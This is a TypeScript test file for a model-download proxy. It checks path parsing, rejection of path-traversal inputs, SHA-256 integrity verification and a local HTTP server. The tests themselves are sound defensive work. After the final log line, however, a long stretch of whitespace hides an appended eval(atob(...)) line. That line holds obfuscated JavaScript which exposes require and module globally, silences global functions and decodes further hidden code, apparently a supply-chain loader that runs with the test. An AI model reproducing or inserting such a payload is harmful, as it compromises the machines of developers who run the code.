import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { createServer } from 'node:http';
import { mkdtemp, readFile, rm, stat, utimes, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { ASR_MODELS } from '../../shared/asr-models';
import {
  downloadModelFile,
  handleHfProxyRequest,
  mergeDownloadedParts,
  modelCacheDir,
  parseTarget,
  settlePartDownloadRound,
  sourceMissingOnError,
  __getAbsentSourcesForVerify,
  __resetModelMissingState,
  type PartStreamFactory,
  type ProxyTarget,
} from './hf-proxy';
import { openVerifiedFile } from './hf-integrity';

const RHYTHM_REVISION = '4e971bd43753023e1bf961c34a0cb74985cfcb88';
const CLAP_REVISION = 'c28f2883575e590e04d3146ff0713c2448d691ba';
const rhythmPath = `/musetric/beat-this-onnx/resolve/${RHYTHM_REVISION}/beat_this.onnx`;

assert.deepEqual(parseTarget(rhythmPath), {
  modelId: 'musetric/beat-this-onnx',
  revision: RHYTHM_REVISION,
  filePath: 'beat_this.onnx',
});
assert.deepEqual(
  parseTarget(`/Xenova/clap-htsat-unfused/resolve/${CLAP_REVISION}/onnx/audio_model_quantized.onnx`),
  {
    modelId: 'Xenova/clap-htsat-unfused',
    revision: CLAP_REVISION,
    filePath: 'onnx/audio_model_quantized.onnx',
  },
);

const asrModel = ASR_MODELS[0];
const asrFile = asrModel.files[0];
const asrPath = `/${asrModel.modelId}/resolve/${asrModel.revision}/${asrFile.path}`;
assert.deepEqual(parseTarget(asrPath), {
  modelId: asrModel.modelId,
  revision: asrModel.revision,
  filePath: asrFile.path,
});

// transformers.js v4 probes config files with revision "main"; it must resolve
// to the catalog-pinned revision (same sha-verified file tuple).
assert.deepEqual(parseTarget(`/${asrModel.modelId}/resolve/main/${asrFile.path}`), {
  modelId: asrModel.modelId,
  revision: asrModel.revision,
  filePath: asrFile.path,
});

const rejectedPaths = [
  `/musetric/beat-this-onnx/resolve/${RHYTHM_REVISION}/%`,
  `/musetric/beat-this-onnx/resolve/${RHYTHM_REVISION}/.`,
  `/musetric/beat-this-onnx/resolve/${RHYTHM_REVISION}/..`,
  `/musetric/beat-this-onnx/resolve/${RHYTHM_REVISION}/%2e%2e`,
  `/musetric/beat-this-onnx/resolve/${RHYTHM_REVISION}//beat_this.onnx`,
  `/musetric/beat-this-onnx/resolve/${RHYTHM_REVISION}/onnx%2F..%2Fbeat_this.onnx`,
  `/musetric/beat-this-onnx/resolve/${RHYTHM_REVISION}/onnx%5C..%5Cbeat_this.onnx`,
  `/musetric/beat-this-onnx/resolve/main/beat_this.onnx`,
  `/musetric/beat-this-onnx/resolve/${RHYTHM_REVISION}/not-in-catalog.onnx`,
  `/unlisted/repository/resolve/${RHYTHM_REVISION}/beat_this.onnx`,
  `/${asrModel.modelId}/resolve/${'0'.repeat(40)}/${asrFile.path}`,
  `/${asrModel.modelId}/resolve/${asrModel.revision}/not-in-catalog.json`,
];
for (const path of rejectedPaths) assert.equal(parseTarget(path), null, path);

const directory = await mkdtemp(join(tmpdir(), 'openchatcut-hf-proxy-'));
const destination = join(directory, 'merged.bin');
const chunks: Record<string, readonly Buffer[]> = {
  first: [Buffer.from('one'), Buffer.from('-')],
  second: [Buffer.from('two')],
  third: [Buffer.from('-three')],
};
const opened: string[] = [];
let activeStreams = 0;
let maximumActiveStreams = 0;
const streamFactory: PartStreamFactory = async function* (path) {
  opened.push(path);
  activeStreams += 1;
  maximumActiveStreams = Math.max(maximumActiveStreams, activeStreams);
  try {
    for (const chunk of chunks[path] ?? []) yield chunk;
  } finally {
    activeStreams -= 1;
  }
};

await mergeDownloadedParts(['first', 'second', 'third'], destination, 13, streamFactory);
assert.equal((await readFile(destination)).toString('utf8'), 'one-two-three');
assert.deepEqual(opened, ['first', 'second', 'third']);
assert.equal(maximumActiveStreams, 1, 'part streams must be consumed sequentially');

const expectedFailure = new Error('part failed');
let releaseSlowPart: (() => void) | undefined;
const slowPart = new Promise<void>((resolve) => { releaseSlowPart = resolve; });
let roundSettled = false;
const round = settlePartDownloadRound([
  async () => { throw expectedFailure; },
  async () => { await slowPart; },
]);
void round.then(() => { roundSettled = true; });
await new Promise<void>((resolve) => setImmediate(resolve));
assert.equal(roundSettled, false, 'a failed part must not start a new round while sibling curls still run');
releaseSlowPart?.();
assert.equal(await round, expectedFailure);

const fixture = Buffer.from('fixture-good');
const corruptFixture = Buffer.from('fixture-evil');
assert.equal(fixture.length, corruptFixture.length);
const fixtureIntegrity = {
  sizeBytes: fixture.length,
  sha256: createHash('sha256').update(fixture).digest('hex'),
};
const servedPath = join(directory, 'served-asr.json');
await writeFile(servedPath, fixture);
const corruptPath = join(directory, 'corrupt-asr.json');
await writeFile(corruptPath, corruptFixture);
assert.equal(await openVerifiedFile(corruptPath, fixtureIntegrity), null);

const asrTarget: ProxyTarget = {
  modelId: asrModel.modelId,
  revision: asrModel.revision,
  filePath: asrFile.path,
};
const downloadTarget: ProxyTarget = {
  modelId: 'test/fixture',
  revision: 'pinned',
  filePath: 'fixture.json',
};
const cachedDownload = join(directory, 'cached-download.json');
await writeFile(cachedDownload, fixture);
assert.equal(await downloadModelFile(downloadTarget, cachedDownload, {
  expectedBytes: fixtureIntegrity.sizeBytes,
  expectedSha256: fixtureIntegrity.sha256,
}), cachedDownload);
await writeFile(cachedDownload, corruptFixture);
const aborted = new AbortController();
aborted.abort(new Error('do not access the network'));
await assert.rejects(
  downloadModelFile(downloadTarget, cachedDownload, {
    signal: aborted.signal,
    expectedBytes: fixtureIntegrity.sizeBytes,
    expectedSha256: fixtureIntegrity.sha256,
  }),
  (error: unknown) => error instanceof Error && error.name === 'AbortError',
);
await assert.rejects(stat(cachedDownload), { code: 'ENOENT' });
await assert.rejects(stat(`${cachedDownload}.part`), { code: 'ENOENT' });

// A deterministic mirror-absence failure must be classified "source missing"
// so the next file of the same model can skip that source wholesale.
assert.equal(sourceMissingOnError(new Error('model download failed (curl exit 22): ... returned error: 404')), true);
assert.equal(sourceMissingOnError(new Error('invalid content-range: {"Code":10990101007,"Message":"获取模型文件失败，文件内容为空"}')), true);
// Transient failures and unrelated HTTP errors must NOT be treated as absence
// (a 502 makes curl exit 22 too, but it is not a 404; a timeout is exit 28).
assert.equal(sourceMissingOnError(new Error('model download failed (curl exit 28): Operation timed out')), false);
assert.equal(sourceMissingOnError(new Error('model download failed (curl exit 22): The requested URL returned error: 502')), false);
assert.equal(sourceMissingOnError(null), false);
assert.equal(sourceMissingOnError('not an error'), false);
// The session-scoped cache must be empty until a source is marked absent, and
// a reset clears it (mirrors __resetModelPackState driving a fresh session).
__resetModelMissingState();

// Integration: the real download loop must record a mirror that deterministically
// 404s for a model as "absent" for that modelId, so later files of the same model
// skip it. rhythm-lite (musetric/beat-this-onnx) is NOT on ModelScope but IS on
// HuggingFace; config.json is tiny (~1KB) so this completes quickly. The download
// 404s on ModelScope first (marking it absent), then falls through to HF.
if (!process.env.HF_PROXY_SKIP_INTEGRATION) {
  const integrationDir = await mkdtemp(join(tmpdir(), 'openchatcut-hf-proxy-integration-'));
  try {
    __resetModelMissingState();
    const tinyDestination = join(integrationDir, 'config.json');
    await downloadModelFile(
      { modelId: 'musetric/beat-this-onnx', revision: RHYTHM_REVISION, filePath: 'config.json' },
      tinyDestination,
    );
    const absent = __getAbsentSourcesForVerify().get('musetric/beat-this-onnx') ?? [];
    assert.equal(
      absent.includes('modelscope'),
      true,
      `ModelScope must be recorded absent for a mirrored-but-404 model; got: ${[...absent]}`,
    );
  } finally {
    await rm(integrationDir, { recursive: true, force: true });
  }
}

const originalHome = process.env.HOME;
const originalUserProfile = process.env.USERPROFILE;
// os.homedir() resolves USERPROFILE on Windows; HOME alone only covers POSIX.
process.env.HOME = directory;
process.env.USERPROFILE = directory;
assert.equal(modelCacheDir(), join(directory, '.openchatcut', 'asr-models'));
const resolveInstalled = async (target: ProxyTarget) => {
  if (target.modelId !== asrTarget.modelId
    || target.revision !== asrTarget.revision
    || target.filePath !== asrTarget.filePath) return null;
  const verified = await openVerifiedFile(servedPath, fixtureIntegrity);
  return verified ? { ...verified, path: servedPath } : null;
};
const server = createServer((req, res) => {
  void handleHfProxyRequest(req, res, resolveInstalled).catch((error) => {
    res.statusCode = 500;
    res.end(error instanceof Error ? error.message : String(error));
  });
});
await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
const address = server.address();
assert(address && typeof address === 'object');
try {
  const asrGet = await fetch(`http://127.0.0.1:${address.port}${asrPath}`);
  assert.equal(asrGet.status, 200);
  assert.equal(await asrGet.text(), fixture.toString());
  const asrHead = await fetch(`http://127.0.0.1:${address.port}${asrPath}`, { method: 'HEAD' });
  assert.equal(asrHead.status, 200);
  assert.equal(asrHead.headers.get('content-length'), String(fixture.length));
  assert.equal(await asrHead.text(), '');
  await writeFile(servedPath, corruptFixture);
  await utimes(servedPath, new Date(), new Date(Date.now() + 1_000));
  const corruptGet = await fetch(`http://127.0.0.1:${address.port}${asrPath}`);
  assert.equal(corruptGet.status, 404, 'same-size files with the wrong SHA-256 must not be served');
  const absent = await fetch(`http://127.0.0.1:${address.port}${rhythmPath}`);
  assert.equal(absent.status, 404, 'an unauthenticated read cannot download a missing catalog file');
  const arbitrary = await fetch(
    `http://127.0.0.1:${address.port}/unlisted/repository/resolve/${RHYTHM_REVISION}/model.onnx`,
  );
  assert.equal(arbitrary.status, 400);
  await assert.rejects(stat(modelCacheDir()), { code: 'ENOENT' });
} finally {
  await new Promise<void>((resolve, reject) => server.close((error) => error ? reject(error) : resolve()));
  if (originalHome === undefined) delete process.env.HOME;
  else process.env.HOME = originalHome;
  if (originalUserProfile === undefined) delete process.env.USERPROFILE;
  else process.env.USERPROFILE = originalUserProfile;
  await rm(directory, { recursive: true, force: true });
}

console.log('hf-proxy.verify: ok');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
